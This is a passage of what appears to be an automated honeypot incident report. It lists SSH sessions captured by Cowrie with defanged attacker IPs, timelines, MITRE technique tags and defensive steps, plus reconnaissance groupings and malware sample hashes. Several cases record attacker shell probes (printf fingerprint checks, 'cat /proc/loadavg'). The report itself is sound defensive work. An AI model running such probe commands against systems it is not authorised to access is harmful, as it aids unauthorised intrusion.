| `2026-12-04 12:32:39` | `cowrie.login.success` |
| `2026-12-04 12:32:39` | `cowrie.direct-tcpip.request` |
| `2026-12-04 12:32:39` | `cowrie.direct-tcpip.data` |
| `2026-12-04 12:32:39` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-80ea3c44d101

| Field | Detail |
|---|---|
| **Source IP** | `187.84.150[.]82` |
| **First Seen** | 2026-12-04 13:05 |
| **Last Seen** | 2026-12-04 13:05 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:05:26` | `cowrie.session.connect` |
| `2026-12-04 13:05:26` | `cowrie.client.version` |
| `2026-12-04 13:05:26` | `cowrie.client.kex` |
| `2026-12-04 13:05:26` | `cowrie.login.success` |
| `2026-12-04 13:05:27` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `187.84.150[.]82` to AbuseIPDB if not already reported
- [ ] Block `187.84.150[.]82` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fe9ffb1a46f4

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-04 13:20 |
| **Last Seen** | 2026-12-04 13:20 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:20:51` | `cowrie.session.connect` |
| `2026-12-04 13:20:51` | `cowrie.client.version` |
| `2026-12-04 13:20:51` | `cowrie.client.kex` |
| `2026-12-04 13:20:51` | `cowrie.login.success` |
| `2026-12-04 13:20:52` | `cowrie.direct-tcpip.request` |
| `2026-12-04 13:20:52` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 13:20:52` | `cowrie.direct-tcpip.data` |
| `2026-12-04 13:20:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8cbd28c7f59b

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-04 13:21 |
| **Last Seen** | 2026-12-04 13:21 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:21:40` | `cowrie.session.connect` |
| `2026-12-04 13:21:40` | `cowrie.client.version` |
| `2026-12-04 13:21:40` | `cowrie.client.kex` |
| `2026-12-04 13:21:40` | `cowrie.login.success` |
| `2026-12-04 13:21:41` | `cowrie.direct-tcpip.request` |
| `2026-12-04 13:21:41` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 13:21:41` | `cowrie.direct-tcpip.data` |
| `2026-12-04 13:21:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-95f7e78b21b8

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-04 13:23 |
| **Last Seen** | 2026-12-04 13:23 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:23:48` | `cowrie.session.connect` |
| `2026-12-04 13:23:48` | `cowrie.client.version` |
| `2026-12-04 13:23:48` | `cowrie.client.kex` |
| `2026-12-04 13:23:48` | `cowrie.login.success` |
| `2026-12-04 13:23:48` | `cowrie.direct-tcpip.request` |
| `2026-12-04 13:23:49` | `cowrie.direct-tcpip.ja4` |
| `2026-12-04 13:23:49` | `cowrie.direct-tcpip.data` |
| `2026-12-04 13:23:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-dc15cda9605c

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]78` |
| **First Seen** | 2026-12-04 13:33 |
| **Last Seen** | 2026-12-04 13:33 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:33:48` | `cowrie.session.connect` |
| `2026-12-04 13:33:48` | `cowrie.login.success` |
| `2026-12-04 13:33:48` | `cowrie.session.params` |
| `2026-12-04 13:33:49` | `cowrie.log.closed` |
| `2026-12-04 13:33:49` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]78` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]78` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fe25801dee6f

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-04 13:33 |
| **Last Seen** | 2026-12-04 13:34 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_dde8f6d70b20d4a975e5bd60db06e65d_small_control'"'"' '"'"'check_dde8f6d70b20d4a975e5bd60db06e65d'"'"'', printf '\n%s|%s\n' 'check_dde8f6d70b20d4a975e5bd60db06e65d_small_control' 'check_dde8f6d70b20d4a975e5bd60db06e65d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_dde8f6d70b20d4a975e5bd60db06e65d_small_math'"'"' "$((977*759+64))"', (977*759+64, printf '\n%s|%s\n' 'check_dde8f6d70b20d4a975e5bd60db06e65d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:33:56` | `cowrie.session.connect` |
| `2026-12-04 13:33:57` | `cowrie.client.version` |
| `2026-12-04 13:33:57` | `cowrie.client.kex` |
| `2026-12-04 13:34:01` | `cowrie.login.success` |
| `2026-12-04 13:34:03` | `cowrie.client.size` |
| `2026-12-04 13:34:04` | `cowrie.session.params` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| `2026-12-04 13:34:05` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-11d9304c2260

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-04 13:36 |
| **Last Seen** | 2026-12-04 13:36 |
| **Session Duration** | 16s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4ee28621caed35b3c399579bbaddcedb_small_control'"'"' '"'"'check_4ee28621caed35b3c399579bbaddcedb'"'"'', printf '\n%s|%s\n' 'check_4ee28621caed35b3c399579bbaddcedb_small_control' 'check_4ee28621caed35b3c399579bbaddcedb', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4ee28621caed35b3c399579bbaddcedb_small_math'"'"' "$((255*644+19))"', (255*644+19, printf '\n%s|%s\n' 'check_4ee28621caed35b3c399579bbaddcedb_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:36:22` | `cowrie.session.connect` |
| `2026-12-04 13:36:23` | `cowrie.client.version` |
| `2026-12-04 13:36:23` | `cowrie.client.kex` |
| `2026-12-04 13:36:28` | `cowrie.login.success` |
| `2026-12-04 13:36:31` | `cowrie.client.size` |
| `2026-12-04 13:36:31` | `cowrie.session.params` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| `2026-12-04 13:36:32` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b0b00722573b

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-04 13:38 |
| **Last Seen** | 2026-12-04 13:38 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 13:38:47` | `cowrie.session.connect` |
| `2026-12-04 13:38:48` | `cowrie.client.version` |
| `2026-12-04 13:38:48` | `cowrie.client.kex` |
| `2026-12-04 13:38:56` | `cowrie.login.success` |
| `2026-12-04 13:38:57` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9f24d18e64fd

| Field | Detail |
|---|---|
| **Source IP** | `201.249.89[.]102` |
| **First Seen** | 2026-12-04 14:09 |
| **Last Seen** | 2026-12-04 14:09 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cat /proc/loadavg` |
| **TTPs (MITRE)** | T1078 · T1083 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-04 14:09:15` | `cowrie.session.connect` |
| `2026-12-04 14:09:15` | `cowrie.client.version` |
| `2026-12-04 14:09:15` | `cowrie.client.kex` |
| `2026-12-04 14:09:15` | `cowrie.login.success` |
| `2026-12-04 14:09:16` | `cowrie.session.params` |
| `2026-12-04 14:09:16` | `cowrie.command.input` |
| `2026-12-04 14:09:16` | `cowrie.log.closed` |
| `2026-12-04 14:09:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `201.249.89[.]102` to AbuseIPDB if not already reported
- [ ] Block `201.249.89[.]102` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (33) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-2d373856ee30 | HIGH | `176.53.159[.]196` | 2026-12-04 14:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-1c14ce6164d8 | HIGH | `195.178.110[.]78` | 2026-12-04 14:41 | Y | 0 | 0 | `T1078` |
| IR-5272075b3716 | HIGH | `159.223.26[.]46` | 2026-12-04 14:58 | Y | 0 | 0 | `T1078` |
| IR-fd0bdef2a030 | HIGH | `159.223.26[.]46` | 2026-12-04 14:59 | Y | 8 | 0 | `T1078` |
| IR-031a15d749a2 | HIGH | `164.92.245[.]238` | 2026-12-04 14:59 | Y | 3 | 0 | `T1078` |
| IR-fd5377e6c211 | HIGH | `164.90.181[.]212` | 2026-12-04 14:59 | Y | 2 | 0 | `T1078` |
| IR-8a1932103862 | HIGH | `193.47.62[.]148` | 2026-12-04 15:13 | Y | 1 | 0 | `T1078 · T1592` |
| IR-4d9de3be90b9 | HIGH | `138.226.239[.]234` | 2026-12-04 15:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a326dc06c27c | HIGH | `77.90.185[.]29` | 2026-12-04 15:24 | Y | 0 | 0 | `T1078 · T1592` |
| IR-4737c9efd0f9 | HIGH | `80.94.95[.]118` | 2026-12-04 15:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-b49a458da0ca | HIGH | `176.53.159[.]196` | 2026-12-04 16:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0d7518a5cb48 | HIGH | `193.47.62[.]148` | 2026-12-04 16:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-51860831e359 | HIGH | `78.128.112[.]74` | 2026-12-04 16:16 | Y | 1 | 0 | `T1078 · T1592` |
| IR-9332c3e65ad9 | HIGH | `142.93.174[.]138` | 2026-12-04 16:18 | Y | 0 | 0 | `T1078` |
| IR-2875a897f547 | HIGH | `142.93.174[.]138` | 2026-12-04 16:19 | Y | 8 | 0 | `T1078` |
| IR-d3e7d3d34011 | HIGH | `209.38.231[.]113` | 2026-12-04 16:19 | Y | 3 | 0 | `T1078` |
| IR-36feab21d6c9 | HIGH | `167.99.142[.]193` | 2026-12-04 16:42 | Y | 2 | 0 | `T1078` |
| IR-cf91a9778032 | HIGH | `195.178.110[.]26` | 2026-12-04 16:56 | Y | 1 | 0 | `T1078 · T1592` |
| IR-f09e74c1f2cd | HIGH | `104.244.79[.]113` | 2026-12-04 17:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8a7e0cad4714 | HIGH | `137.184.102[.]54` | 2026-12-04 17:20 | Y | 3 | 0 | `T1078` |
| IR-05498b2969b0 | HIGH | `137.184.102[.]54` | 2026-12-04 17:20 | Y | 1 | 0 | `T1078` |
| IR-a8f18b5168d6 | HIGH | `195.178.110[.]204` | 2026-12-04 17:23 | Y | 0 | 0 | `T1078` |
| IR-749cd996a915 | HIGH | `80.94.95[.]118` | 2026-12-04 17:29 | Y | 0 | 0 | `T1078 · T1592` |
| IR-65035c84d666 | HIGH | `77.90.185[.]29` | 2026-12-04 17:30 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2fc81ed59185 | HIGH | `213.230.127[.]104` | 2026-12-04 17:51 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-5eb9a7b71d2d | HIGH | `213.230.127[.]104` | 2026-12-04 17:51 | Y | 0 | 0 | `T1078 · T1592` |
| IR-dd68921f9a06 | HIGH | `195.178.110[.]26` | 2026-12-04 18:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-2f8cc827814a | HIGH | `193.47.62[.]148` | 2026-12-04 18:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-231331384b5b | HIGH | `212.56.43[.]199` | 2026-12-04 18:19 | Y | 4 | 0 | `T1078 · T1083` |
| IR-883f2fd84fff | HIGH | `109.160.32[.]130` | 2026-12-04 18:20 | Y | 1 | 0 | `T1078 · T1592` |
| IR-e3514c99994c | HIGH | `176.53.159[.]196` | 2026-12-04 18:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-73306ec1b8b6 | HIGH | `45.198.224[.]192` | 2026-12-04 18:52 | Y | 2 | 0 | `T1078` |
| IR-fbdb12e8d251 | MEDIUM | `77.239.124[.]150` | 2026-12-04 10:55 | N | 1 | 0 | `` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `70.32.86[.]195` | **3** | 2026-12-04 14:45 | 2026-12-04 18:04 | 2m | 0 | `T1592` | 🟢 LOW |
| `109.160.32[.]134` | **2** | 2026-12-04 11:36 | 2026-12-04 13:19 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]78` | **2** | 2026-12-04 13:33 | 2026-12-04 14:41 | 0m | 2 | `T1110.001` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-04 11:15 | 2026-12-04 12:35 | 2m | 0 | `T1592` | 🟢 LOW |
| `104.244.79[.]113` | 1 | 2026-12-04 17:00 | 2026-12-04 17:01 | 2s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `109.160.32[.]130` | 1 | 2026-12-04 18:19 | 2026-12-04 18:19 | 8s | 0 | `T1592` | 🟢 LOW |
| `119.231.153[.]39` | 1 | 2026-12-04 11:20 | 2026-12-04 11:21 | 13s | 0 | `T1592` | 🟢 LOW |
| `137.184.169[.]96` | 1 | 2026-12-04 16:48 | 2026-12-04 16:48 | 33s | 0 | `T1592` | 🟢 LOW |
| `142.93.174[.]138` | 1 | 2026-12-04 16:18 | 2026-12-04 16:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]212` | 1 | 2026-12-04 17:52 | 2026-12-04 17:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]231` | 1 | 2026-12-04 17:34 | 2026-12-04 17:34 | 0s | 0 | `T1592` | 🟢 LOW |
| `151.245.151[.]69` | 1 | 2026-12-04 17:44 | 2026-12-04 17:44 | 0s | 0 | `T1592` | 🟢 LOW |
| `159.223.26[.]46` | 1 | 2026-12-04 14:58 | 2026-12-04 14:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `159.89.97[.]7` | 1 | 2026-12-04 14:59 | 2026-12-04 14:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `161.35.196[.]230` | 1 | 2026-12-04 16:19 | 2026-12-04 16:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `164.92.243[.]194` | 1 | 2026-12-04 14:59 | 2026-12-04 14:59 | 20s | 0 | `T1592` | 🟢 LOW |
| `164.92.245[.]238` | 1 | 2026-12-04 14:59 | 2026-12-04 14:59 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-04 11:56 | 2026-12-04 11:57 | 28s | 0 | `T1592` | 🟢 LOW |
| `165.22.232[.]101` | 1 | 2026-12-04 18:17 | 2026-12-04 18:17 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.227.62[.]247` | 1 | 2026-12-04 14:09 | 2026-12-04 14:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `165.232.126[.]17` | 1 | 2026-12-04 16:19 | 2026-12-04 16:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `170.233.229[.]67` | 1 | 2026-12-04 14:28 | 2026-12-04 14:28 | 32s | 0 | `T1592` | 🟢 LOW |
| `172.236.228[.]220` | 1 | 2026-12-04 11:06 | 2026-12-04 11:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `175.196.131[.]202` | 1 | 2026-12-04 16:24 | 2026-12-04 16:25 | 22s | 0 | `T1592` | 🟢 LOW |
| `181.78.15[.]133` | 1 | 2026-12-04 17:00 | 2026-12-04 17:00 | 13s | 0 | `T1592` | 🟢 LOW |
| `184.105.139[.]67` | 1 | 2026-12-04 12:01 | 2026-12-04 12:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `186.22.94[.]0` | 1 | 2026-12-04 15:11 | 2026-12-04 15:12 | 13s | 0 | `T1592` | 🟢 LOW |
| `187.84.150[.]82` | 1 | 2026-12-04 13:05 | 2026-12-04 13:05 | 0s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | 1 | 2026-12-04 15:11 | 2026-12-04 15:11 | 1s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `195.178.110[.]26` | 1 | 2026-12-04 16:54 | 2026-12-04 16:54 | 0s | 0 | `T1592` | 🟢 LOW |
| `207.154.251[.]59` | 1 | 2026-12-04 16:19 | 2026-12-04 16:20 | 20s | 0 | `T1592` | 🟢 LOW |
| `209.38.231[.]113` | 1 | 2026-12-04 16:19 | 2026-12-04 16:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `212.56.43[.]199` | 1 | 2026-12-04 18:19 | 2026-12-04 18:19 | 0s | 0 | `T1592` | 🟢 LOW |
| `218.152.243[.]192` | 1 | 2026-12-04 11:07 | 2026-12-04 11:08 | 30s | 0 | `T1592` | 🟢 LOW |
| `3.130.168[.]2` | 1 | 2026-12-04 18:12 | 2026-12-04 18:12 | 0s | 0 | `T1592` | 🟢 LOW |
| `31.184.195[.]248` | 1 | 2026-12-04 18:13 | 2026-12-04 18:13 | 0s | 0 | `T1592` | 🟢 LOW |
| `45.142.89[.]251` | 1 | 2026-12-04 14:06 | 2026-12-04 14:06 | 11s | 0 | `T1592` | 🟢 LOW |
| `45.79.207[.]110` | 1 | 2026-12-04 14:43 | 2026-12-04 14:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `61.75.188[.]115` | 1 | 2026-12-04 16:27 | 2026-12-04 16:27 | 29s | 0 | `T1592` | 🟢 LOW |
| `61.76.97[.]173` | 1 | 2026-12-04 15:44 | 2026-12-04 15:44 | 26s | 0 | `T1592` | 🟢 LOW |
| `64.227.41[.]39` | 1 | 2026-12-04 15:33 | 2026-12-04 15:33 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.240.219[.]146` | 1 | 2026-12-04 13:24 | 2026-12-04 13:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `71.6.155[.]70` | 1 | 2026-12-04 18:46 | 2026-12-04 18:46 | 5s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]150` | 1 | 2026-12-04 12:13 | 2026-12-04 12:13 | 2s | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `77.90.185[.]14` | 1 | 2026-12-04 16:09 | 2026-12-04 16:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-04 12:01 | 2026-12-04 12:01 | 6s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-04 16:16 | 2026-12-04 16:16 | 6s | 0 | `T1592` | 🟢 LOW |
| `80.66.83[.]43` | 1 | 2026-12-04 17:48 | 2026-12-04 17:48 | 0s | 0 | `T1592` | 🟢 LOW |
| `86.237.204[.]44` | 1 | 2026-12-04 15:54 | 2026-12-04 15:55 | 13s | 0 | `T1592` | 🟢 LOW |
| `91.242.55[.]192` | 1 | 2026-12-04 18:08 | 2026-12-04 18:08 | 14s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]71` | 1 | 2026-12-04 12:49 | 2026-12-04 12:49 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]75` | 1 | 2026-12-04 13:30 | 2026-12-04 13:30 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
